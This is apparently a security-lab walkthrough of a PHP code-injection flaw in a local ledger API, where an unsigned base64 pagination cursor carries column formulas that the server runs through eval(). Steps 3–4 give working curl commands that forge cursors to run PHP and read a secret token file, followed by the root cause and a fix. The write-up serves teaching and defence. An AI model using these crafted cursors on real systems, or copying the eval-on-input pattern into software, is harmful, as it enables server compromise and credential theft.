# Walkthrough: Ledger API cursor (REST-06)

**Engine:** PHP 8.3 `eval()` (worker `api-ledger-cursor`) · **Account:** `leo.martins` ·
**API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. A page of the ledger

Sign in as `leo.martins` and copy the key from **My account → API access**.

```bash
curl -s 'http://127.0.0.1:8580/api/v2/ledger?limit=3' -H "X-API-Key: <your key from /account>" \
  | jq -c '.rows[0], .next_cursor'
```

```
{"amount":23158.08,"balance":0.0,"currency":"GBP","customer":"Thornbury Precision","days_overdue":330,"due_date":"2026-01-07","invoice_number":"INV-2026-0001","issue_date":"2025-12-08","paid":23158.08,"status":"paid","vat":3859.68}
"eyJhZnRlciI6MywiY29sdW1ucyI6eyJ2YXQiOiJyb3VuZCh7YW1vdW50fSAvIDYsIDIpIn19"
```

Every row has a calculated `vat` column, and `next_cursor` fetches the next page.

## 2. Decode the cursor

The cursor is base64url without padding. Decode it:

```bash
echo 'eyJhZnRlciI6MywiY29sdW1ucyI6eyJ2YXQiOiJyb3VuZCh7YW1vdW50fSAvIDYsIDIpIn19' | tr '_-' '/+' | base64 -d
```

```json
{"after":3,"columns":{"vat":"round({amount} / 6, 2)"}}
```

The server keeps the position *and the column formulas* in the cursor, and the cursor is not signed.

## 3. Change a formula

Write your own cursor (base64url: `+/` become `-_`, `=` removed) and ask for a page with it:

```bash
C=$(printf '%s' '{"after":0,"columns":{"vat":"PHP_VERSION"}}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -s "http://127.0.0.1:8580/api/v2/ledger?limit=1&cursor=$C" -H "X-API-Key: <your key from /account>" \
  | jq -c '.rows[0].vat'
```

```
"8.3.37"
```

A PHP constant was evaluated: the formula is PHP.

## 4. Read the node token

```bash
C=$(printf '%s' "{\"after\":0,\"columns\":{\"vat\":\"file_get_contents('/srv/worker/secrets/node-token')\"}}" \
  | base64 -w0 | tr '+/' '-_' | tr -d '=')
echo $C
curl -s "http://127.0.0.1:8580/api/v2/ledger?limit=1&cursor=$C" -H "X-API-Key: <your key from /account>" \
  | jq -c '.rows[0]'
```

```
eyJhZnRlciI6MCwiY29sdW1ucyI6eyJ2YXQiOiJmaWxlX2dldF9jb250ZW50cygnL3Nydi93b3JrZXIvc2VjcmV0cy9ub2RlLXRva2VuJykifX0
{"amount":23158.08,...,"invoice_number":"INV-2026-0001",...,"vat":"ab76645d6a788ebc1516ad0ccc852fbd"}
```

The `vat` column holds the 32-hex node token of the ledger service, and the lab page reports *The rendering
node's private token was read and returned by ledger.compute*. The token changes with every reset.

## 5. Why it works

NexaFlow checks only the cursor's shape: a position, at most five column names and formulas of up to 500
characters. `vulnerableCompute()` replaces `{amount}` and the other placeholders with `var_export()` of the
row's values and runs `eval('return ' . $expression . ';')` for every row, so the formula is PHP.

## 6. The fix

Switch to the patched build and send the cursor from step 4 again: `422 {"error":{"code":"invalid_column",
"message":"Column 'vat': the formula is not valid."}}`. `secureCompute()` parses formulas with Symfony
ExpressionLanguage, allowing only the ledger fields and `round`, `min`, `max` and `abs`, and evaluates them over
scalar values. The default cursor (`round({amount} / 6, 2)`) works in both builds. A real fix would also sign the
cursor, or keep the column set on the server.
